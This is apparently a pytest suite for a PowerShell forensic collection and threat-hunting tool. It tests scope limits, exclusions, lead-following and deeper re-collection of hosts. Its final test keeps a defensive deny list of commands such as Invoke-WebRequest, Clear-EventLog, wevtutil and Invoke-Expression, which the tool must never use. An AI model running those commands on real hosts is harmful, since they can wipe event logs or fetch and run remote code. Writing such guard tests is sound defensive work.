    def test_a_first_machine_outside_the_scope_or_excluded_is_never_contacted(self, tmp_path):
        r, log, run = loop(tmp_path, "-StartWith web-01,evil-1 -Scope db-02,web-01 -Exclude web-01", start=())
        assert log == [] and {x["host"] for x in run["left"]} == {"web-01", "evil-1"} and "nothing to go on from" in run["stopped"], r.stdout + r.stderr

    def test_a_first_machine_that_is_silent_ends_it_with_the_reason(self, tmp_path):
        r, log, run = loop(tmp_path, "-StartWith app-7 -Scope app-7,db-02", start=())
        assert log == ["collect0 app-7"] and run["could_not_collect"][0]["host"] == "app-7" and "nothing to go on from" in run["stopped"], r.stdout + r.stderr

    def test_what_many_machines_have_does_not_pull_them_all_in(self, tmp_path):
        many = ",".join(f"app-{n}" for n in range(1, 13))
        r, log, run = loop(tmp_path, f"-StartWith web-01 -Scope web-01,db-02,dc-01,{many}", start=(), common="app-*", hits="app-3")
        assert r.returncode == 0, r.stdout + r.stderr
        asked = {h for x in log if x.startswith("collect") for h in x.split(" ")[1].split(",")}
        assert asked == {"web-01", "db-02", "dc-01", "app-3"}                               # app-3 also shows the attacker's address
        assert run["ordinary"][0]["value"] == "C:\\Windows\\Temp\\setup.exe" and run["ordinary"][0]["hosts"] == 12
        assert {x["host"] for x in run["left"]} == {f"app-{n}" for n in range(1, 13)} - {"app-3"} and "many hosts have" in run["left"][0]["reason"]
        said = {q["id"]: q for q in json.loads((tmp_path / "run/complete.json").read_text(encoding="utf-8"))["questions"]}["searched"]
        assert said["state"] == "unsure" and "setup.exe (on 12 of" in " ".join(said["because"])

    def test_what_a_person_gave_is_never_ordinary(self, tmp_path):
        (tmp_path / "i.txt").write_text("C:\\Windows\\Temp\\setup.exe\n", encoding="utf-8")
        many = ",".join(f"app-{n}" for n in range(1, 9))
        r, log, run = loop(tmp_path, f"-Scope {many} -Iocs '{tmp_path}/i.txt'", start=(), common="app-*")
        assert log[1].startswith("collect") and len(log[1].split(",")) == 8 and not run["ordinary"], r.stdout + r.stderr

    def test_stop_ends_it_before_the_next_contact(self, tmp_path):
        r, log, run = loop(tmp_path, f"-StartWith web-01 -Scope web-01,db-02,dc-01 -StopFile '{tmp_path}/stop'", start=(), stop=True)
        assert log == ["collect0 web-01"] and run["stopped"] == "the operator stopped it" and run["finished_at"], r.stdout + r.stderr

    def test_a_hunt_collects_the_scope_lightly_and_ends(self, tmp_path):
        names = ",".join(p.name for p in sorted((CASE.parent / "sample-fleet").iterdir()) if p.is_dir())
        r, log, run = loop(tmp_path, f"-Hunt -Scope {names},off-9 -Exclude dc-11", start=())
        assert r.returncode == 0, r.stdout + r.stderr
        assert len(log) == 1 and log[0].startswith("light ") and "dc-11" not in log[0]
        assert run["stopped"] == "the hunt is done" and run["hunt"]["leads"] >= 8 and run["hunt"]["no_package"] == ["off-9"] and run["hunt"]["not_contacted"][0]["host"] == "dc-11"
        assert not list((tmp_path / "packages").iterdir())                                 # the light packages are never mixed with a case's own

    def test_a_hunt_that_follows_its_strong_leads(self, tmp_path):
        names = ",".join(p.name for p in sorted((CASE.parent / "sample-fleet").iterdir()) if p.is_dir())
        r, log, run = loop(tmp_path, f"-Hunt -FollowLeads -Scope {names}", start=(), case=CASE.parent / "sample-fleet")
        assert r.returncode == 0, r.stdout + r.stderr
        followed = {h["host"] for h in run["hunt"]["followed"]}
        assert "APP-15" in followed and "BKP-18" not in followed                             # the backup server's one-off command has no second sign
        assert log[0].startswith("light ") and log[1].startswith("collect0 ") and "app-15" in log[1] and "bkp-18" not in log[1]
        assert "203.0.113.77" in {i["value"] for i in run["hunt"]["indicators"]}
        shown = (tmp_path / "run/round-01/indicators.txt").read_text(encoding="utf-8")
        assert "203.0.113.77" in shown and "svc_backup" not in (tmp_path / "run/hunt/indicators.txt").read_text(encoding="utf-8")

    def test_a_hunt_beside_linux_servers_and_macs(self, tmp_path):
        """They were collected over SSH before. The loop compares them too, never contacts them, and goes on to the address that a strong lead on one of them names, when it is in the scope."""
        names = ",".join(p.name for p in sorted((CASE.parent / "sample-fleet").iterdir()) if p.is_dir())
        r, log, run = loop(tmp_path, f"-Hunt -FollowLeads -Scope {names},10.0.4.77 -Linux '{(CASE.parent / 'sample-servers').resolve()}' -Servers app-07", start=(), case=CASE.parent / "sample-fleet")
        assert r.returncode == 0, r.stdout + r.stderr
        found = json.loads((tmp_path / "run/hunt/leads.json").read_text(encoding="utf-8"))
        assert found["servers"]["count"] == 15 and run["hunt"]["leads"] == found["count"] + 15
        assert "10.0.4.77" in {h["host"] for h in run["hunt"]["followed"]} and "10.0.4.77" in log[1] and "app-07" not in " ".join(log)

    def test_servers_are_compared_when_no_windows_machine_came_back(self, tmp_path):
        r, log, run = loop(tmp_path, f"-Hunt -Scope off-9 -Linux '{(CASE.parent / 'sample-servers').resolve()}'", start=(), case=CASE.parent / "sample-fleet")
        assert r.returncode == 0 and run["stopped"] == "the hunt is done" and run["hunt"]["leads"] == 15, r.stdout + r.stderr

    def test_a_hunt_keeps_to_its_limit_and_names_the_rest(self, tmp_path):
        r, log, run = loop(tmp_path, "-Hunt -MaxHuntHosts 2 -Scope app-15,app-16,web-13", start=())
        assert log == ["light app-15,app-16"] and run["hunt"]["not_contacted"] == [{"host": "web-13", "reason": "the limit of 2 host(s) for the hunt"}], r.stdout + r.stderr


@needs_pwsh
class TestOnlyCollect:
    def test_another_name_for_an_excluded_host_or_this_workstation(self, tmp_path):
        r, log, run = loop(tmp_path, "-OnlyCollect -StartWith web-01,ops-alias,panel -Scope web-01,ops-alias,panel -Exclude hmi-1", start=(), dns={"web-01": ["10.0.0.1"], "ops-alias": ["10.0.0.9"], "panel": ["10.0.0.5"], "hmi-1": ["10.0.0.5"]})
        assert log == ["collect0 web-01"], r.stdout + r.stderr
        why = {x["host"]: x["reason"] for x in run["left"]}
        assert "another name of this workstation" in why["ops-alias"] and "excluded host (hmi-1)" in why["panel"]

    def test_two_machines_of_one_short_name(self, tmp_path):
        c = tmp_path / "case"
        shutil.copytree(CASE / "db-02", c / "db-02.corp.example")
        r, log, run = loop(tmp_path, "-OnlyCollect -StartWith db-02.corp.example,db-02.b.example -Scope db-02.corp.example,db-02.b.example", start=(), case=c)
        assert run["first"]["got"] == ["db-02.corp.example"] or run["first"]["got"] == "db-02.corp.example", r.stdout + r.stderr
        assert run["could_not_collect"][0]["host"] == "db-02.b.example"

    def test_an_empty_list_is_not_everything(self, tmp_path):
        r, log, run = loop(tmp_path, "-OnlyCollect -StartWith @('') -Scope web-01,db-02", start=())
        assert r.returncode and not log and "is empty" in r.stdout + r.stderr


@needs_pwsh
class TestFurtherBack:
    """v3.3, item 5: a host whose logs begin after the attack there is collected once more, further back."""

    def case(self, tmp_path, late=True, whole=True, oldest="2026-01-01T00:00:00Z", host="web-01", days=0, **row):
        """The sample case, whose `host` was read only from the day after the attack; under <host>-again lies what a second collection brings.
        The other hosts were read 365 days back already, to where their own logs begin, so they ask for nothing.
        web-01 is patient zero, which is read as far back as a collection goes. db-02 is a host like any other."""
        from test_joined import again
        c = tmp_path / "case"
        shutil.copytree(CASE, c)
        for h in ("web-01", "db-02", "dc-01"):
            shutil.rmtree(c / h)
            if h != host:
                again(CASE / h, c / h, "2026-05-03T00:00:00Z", _whole)

        def reach(start, **more):
            return lambda f: f["coverage.json"].update(window_days=7, logs=[{"log": "Security", "oldest_record": oldest}], events=[
                {"log": "Security", "event_id": 4624, "window_start": start, "oldest_read": start, "complete": True, "complete_since": "", "read": 9, "kept": 9, "error": "", "repeats": [], **more}])
        again(CASE / host, c / host, "2026-05-03T00:00:00Z", reach("2026-05-02T11:00:07Z" if late else "2026-04-01T00:00:00Z", **row))
        again(CASE / host, c / f"{host}-again", "2026-05-04T00:00:00Z", lambda f: (reach("2026-04-01T00:00:00Z" if whole else "2026-05-02T11:00:07Z", **({} if whole else row))(f), days and f["coverage.json"].update(window_days=days)))
        return c

    def test_it_goes_further_back_once_and_is_then_done(self, tmp_path):
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01,db-02,dc-01 -Days 5 -CollectWith @{ LiveMemorySeconds = 60 }", start=(), case=self.case(tmp_path))
        assert r.returncode == 0, r.stdout + r.stderr
        deep = [x for x in log if x.startswith("again")]
        assert deep == ["again 365 web-01"], deep                       # patient zero: as far back as a collection goes, whatever -Days says
        f, = run["further"]
        assert (f["host"], f["came"], f["round"]) == ("web-01", True, 1) and "logons were read whole only from 2026-05-02T10:00:00Z" in f["reason"] and "It is patient zero" in f["reason"]
        said = {q["id"]: q for q in json.loads((tmp_path / "run/complete.json").read_text(encoding="utf-8"))["questions"]}
        assert said["reach"]["state"] == "yes" and not run["not_again"] and "names no further host" in run["stopped"]
        first = json.loads((tmp_path / "run/round-01/collect.json").read_text(encoding="utf-8"))["again"]
        assert first[0]["host"] == "web-01"                                                # on the list before anything was contacted

    def test_another_host_is_read_from_two_days_before_the_attack_there(self, tmp_path):
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01,db-02,dc-01 -Days 5", start=(), case=self.case(tmp_path, host="db-02"))
        deep = [x for x in log if x.startswith("again")]
        assert len(deep) == 1 and deep[0].split(" ")[2] == "db-02", r.stdout + r.stderr
        back = (datetime.now(timezone.utc) - datetime(2026, 4, 30, 9, 31, tzinfo=timezone.utc)).days + 1      # two days before the attack shows there
        assert int(deep[0].split(" ")[1]) == max(5, min(365, back)), deep
        assert run["further"][0]["came"] and "patient zero" not in run["further"][0]["reason"] and not run["not_again"]

    def test_when_it_does_not_help_it_stops_asking(self, tmp_path):
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01,db-02,dc-01", start=(), case=self.case(tmp_path, whole=False, host="db-02"))
        assert len([x for x in log if x.startswith("again")]) == 2 and "2 time(s) already" in json.dumps(run["not_again"]), r.stdout + r.stderr

    def test_patient_zero_is_not_asked_again_once_it_was_read_as_far_back_as_a_collection_goes(self, tmp_path):
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01,db-02,dc-01", start=(), case=self.case(tmp_path, whole=False, days=365))
        assert [x for x in log if x.startswith("again")] == ["again 365 web-01"], r.stdout + r.stderr
        assert "365 days back at most, it was read that far already" in json.dumps(run["not_again"]) and run["further"][0]["came"]

    def test_patient_zero_that_brings_nothing_is_tried_once(self, tmp_path):
        c = self.case(tmp_path)
        shutil.rmtree(c / "web-01-again")
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01,db-02,dc-01", start=(), case=c)
        assert [x for x in log if x.startswith("again")] == ["again 365 web-01"] and not run["further"][0]["came"], r.stdout + r.stderr
        assert "1 time(s), and the last time no package came back" in json.dumps(run["not_again"])

    def test_patient_zero_and_a_domain_controller_may_be_asked_more_often_than_other_hosts(self, tmp_path):
        """Each new collection brings a package, and none of them reaches back: up to five times, and never without an end."""
        from test_joined import again
        c = self.case(tmp_path, whole=False)
        for n in range(1, 7):           # what the second to the seventh collection would bring: the stand-in gives <host>-again<n> then
            again(c / "web-01-again", c / f"web-01-again{n}", f"2026-05-{4 + n:02d}T00:00:00Z")
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01,db-02,dc-01 -MaxRounds 12", start=(), case=c)
        assert [x for x in log if x.startswith("again")] == ["again 365 web-01"] * 5 and "5 time(s) already" in json.dumps(run["not_again"]), r.stdout + r.stderr
        assert all(x["came"] for x in run["further"])

    def test_with_zero_nobody_is_asked_again(self, tmp_path):
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01,db-02,dc-01 -FurtherTimes 0", start=(), case=self.case(tmp_path))
        assert not [x for x in log if x.startswith("again")] and "switched off" in json.dumps(run["not_again"]), r.stdout + r.stderr

    def test_a_log_that_no_longer_reaches_back_is_not_asked_again(self, tmp_path):
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01,db-02,dc-01", start=(), case=self.case(tmp_path, oldest="2026-05-02T11:00:07Z"))
        assert not [x for x in log if x.startswith("again")] and "itself begins later than the attack" in json.dumps(run["not_again"]), r.stdout + r.stderr

    def test_an_excluded_host_and_one_outside_the_scope_are_left_alone(self, tmp_path):
        c = self.case(tmp_path)
        for n, args in enumerate(("-Scope web-01,db-02,dc-01 -Exclude web-01", "-Scope db-02,dc-01", "-Scope web-01,db-02,dc-01 -FurtherTimes 0")):
            t = tmp_path / str(n)
            t.mkdir()
            r, log, run = loop(t, args, start=(), case=c, put=c / "web-01")
            assert not [x for x in log if x.startswith("again") or x == "collect0 web-01"], r.stdout + r.stderr
            assert run["not_again"] and any(w in run["not_again"][0]["reason"] for w in ("excluded", "outside the authorized scope", "switched off")), run["not_again"]

    def test_a_machine_is_known_by_what_its_package_says(self, tmp_path):
        """Collected once under an alias: its own name and address still hold it back."""
        from test_joined import again
        c = self.case(tmp_path)
        again(c / "web-01", c / "jump-1", "2026-05-03T00:00:00Z", manifest=lambda m: m["collection"].update(target="jump-1"))
        for n, args in enumerate(("-Exclude web-01", "-Exclude web-01.corp.example", "-Exclude 192.0.2.0/28", "")):
            t = tmp_path / str(n)
            t.mkdir()
            r, log, run = loop(t, f"-Scope jump-1 {args}", start=(), case=c, put=c / "jump-1", name="" if args else "WEB-01")
            assert not [x for x in log if x.startswith("again")] and run["not_again"], (args, r.stdout + r.stderr)

    def test_one_that_brings_nothing_is_tried_twice_and_did_not_answer(self, tmp_path):
        c = self.case(tmp_path, host="db-02")
        shutil.rmtree(c / "db-02-again")
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01,db-02,dc-01", start=(), case=c)
        assert len([x for x in log if x.startswith("again")]) == 2 and not any(x["came"] for x in run["further"]), r.stdout + r.stderr
        assert "2 time(s) already, and no package came back" in run["not_again"][0]["reason"] and run["could_not_collect"][0]["host"] == "db-02"
        said = {q["id"]: q for q in json.loads((tmp_path / "run/complete.json").read_text(encoding="utf-8"))["questions"]}
        assert said["answered"]["state"] == "no" and "The investigation could not: it was collected again" in " ".join(said["reach"]["next"])

    def test_a_machine_that_came_back_is_not_called_silent_when_the_analysis_fails(self, tmp_path):
        c = self.case(tmp_path)
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01", start=(), case=c, python="""import os, sys, subprocess
if 'targets' in sys.argv and os.path.exists(os.environ['FAKE_LOG']) and 'again' in open(os.environ['FAKE_LOG']).read(): sys.exit(3)
sys.exit(subprocess.call([sys.executable, '-m', 'afa.cli', *sys.argv[3:]]))
""")
        assert run["stopped"].startswith("an error:") and run["further"][0]["came"] is True and not run["could_not_collect"], r.stdout + r.stderr

    def test_stop_before_it_is_never_written_down_as_a_try(self, tmp_path):
        c = self.case(tmp_path)
        shutil.copytree(c / "web-01", tmp_path / "packages-start" / "web-01")
        r, log, run = loop(tmp_path, f"-Scope web-01,db-02,dc-01 -StopFile '{tmp_path}/stop'", start=(), case=c, put=c / "web-01", stop=True)
        assert not [x for x in log if x.startswith("again")] and run["further"] == [] and "stopped it" in json.dumps(run["not_again"]), r.stdout + r.stderr

    def test_whole_logs_ask_for_nothing(self, tmp_path):
        r, log, run = loop(tmp_path, "-StartWith web-01 -Scope web-01,db-02,dc-01", start=(), case=self.case(tmp_path, late=False))
        assert not [x for x in log if x.startswith("again")] and not run["further"] and not run["not_again"], r.stdout + r.stderr


@needs_pwsh
def test_an_empty_sweep_never_becomes_a_collection(tmp_path):
    r = pwsh(f"{MOCK}; & ./{COLLECTOR} -Sweep '' -ComputerName web-1 -OutputPath '{tmp_path}'; 'contacts=' + $global:contacts.Count")
    assert "-Sweep needs the file" in r.stdout + r.stderr and "contacts=1" not in r.stdout


@needs_pwsh
def test_a_collection_that_was_cut_off_leaves_nothing_behind(tmp_path):
    """The folder of a run given up is removed by its name, and named when that fails. Nothing else can be removed."""
    code = COLLECTOR.read_text(encoding="utf-8")
    f = code[code.index("function Remove-Staging"):code.index("# ---- write a normalized package with manifest")]
    (tmp_path / "Temp" / "AFA-0123456789ab").mkdir(parents=True)
    (tmp_path / "Temp" / "keep").mkdir()
    r = pwsh(f"$env:SystemRoot = '{tmp_path}'; function Invoke-Command {{ param($ComputerName, $ArgumentList, [switch]$AsJob, $ScriptBlock, $ErrorAction) if ($ComputerName -eq 'gone') {{ throw 'x' }}; Start-Job -ScriptBlock ([scriptblock]::Create(\"$ScriptBlock\")) -ArgumentList $ArgumentList }}\n"
             f"{f}\nRemove-Staging a 'keep'; Remove-Staging a '..'; Remove-Staging a ''; Remove-Staging gone 'AFA-0123456789ab'; Remove-Staging a 'AFA-0123456789ab'")
    assert "may still be in" in r.stdout and "was removed" in r.stdout, r.stdout + r.stderr
    if "\\" in str(tmp_path):
        assert not (tmp_path / "Temp" / "AFA-0123456789ab").exists()
    assert (tmp_path / "Temp" / "keep").exists()
    assert "Remove-Staging $cn $stageName" in code and "$stageName, '', $FileScanSeconds" in code


@needs_pwsh
def test_a_link_is_never_followed(tmp_path):
    code = CHECK.read_text()
    shared = COLLECTOR.read_text(encoding="utf-8")
    f = shared[shared.index("  function Get-FailureState"):shared.index("  function Add-Source(")] + code[code.index("function Get-NotLocal"):code.index("# ---- what goes first")]
    (tmp_path / "real").mkdir()
    (tmp_path / "real" / "u.txt").write_text("x")
    (tmp_path / "link").symlink_to(tmp_path / "real", target_is_directory=True)
    # Linux has no drive letters: the walk itself is checked, below a stand-in for the drive test
    f = f.replace("if ($path -notmatch '^[A-Za-z]:\\\\')", "if ($false)").replace("-ne [System.IO.DriveType]::Fixed", "-eq 'none'").replace("$path.Substring(0, 1)", f"'{Path(tmp_path.anchor).as_posix()}'").replace("$path.Substring(0, 3)", f"'{Path(tmp_path.anchor).as_posix()}'").replace("$path.Substring(3)", f"$path.Substring({len(tmp_path.anchor)})")
    r = pwsh(f"{f}\n\"a=$(Get-NotLocal '{tmp_path}/real/u.txt')\"; \"b=$(Get-NotLocal '{tmp_path}/link/u.txt')\"; \"c=$(Get-NotLocal '{tmp_path}/real/none')\"")
    assert "a=\n" in r.stdout.replace("\r", "") and "b=behind a link" in r.stdout and "c=\n" in r.stdout.replace("\r", ""), r.stdout + r.stderr


def test_the_scripts_hold_nothing_they_must_not():
    for p in (CHECK, LOOP):
        assert p.read_bytes().isascii()          # Windows PowerShell 5.1 reads a file without a BOM as ANSI
        code = p.read_text().split("#>", 1)[-1]
        code = "\n".join(re.sub(r"(^|\s)#.*", "", x) for x in code.splitlines()).lower()
        for word in ("Invoke-WebRequest", "Invoke-RestMethod", "WebClient", "Clear-EventLog", "wevtutil", "Set-Item", "Remove-Item", "Stop-Process", "Start-Process", "Enable-PSRemoting", "TrustedHosts", "Add-Type",
                     "OpenProcess", "Stop-Service", "Start-Service", "SetInfo", "CommitChanges", "Invoke-Expression", "CredSSP"):
            assert word.lower() not in code, f"{p}: {word}"
    check = CHECK.read_text()
    assert not re.search(r"Set-Content|Out-File|WriteAll|Copy-Item|New-Item\b|New-PSSession|Invoke-Command|Test-NetConnection|Resolve-DnsName|\[System\.Net\.Dns\]", check)
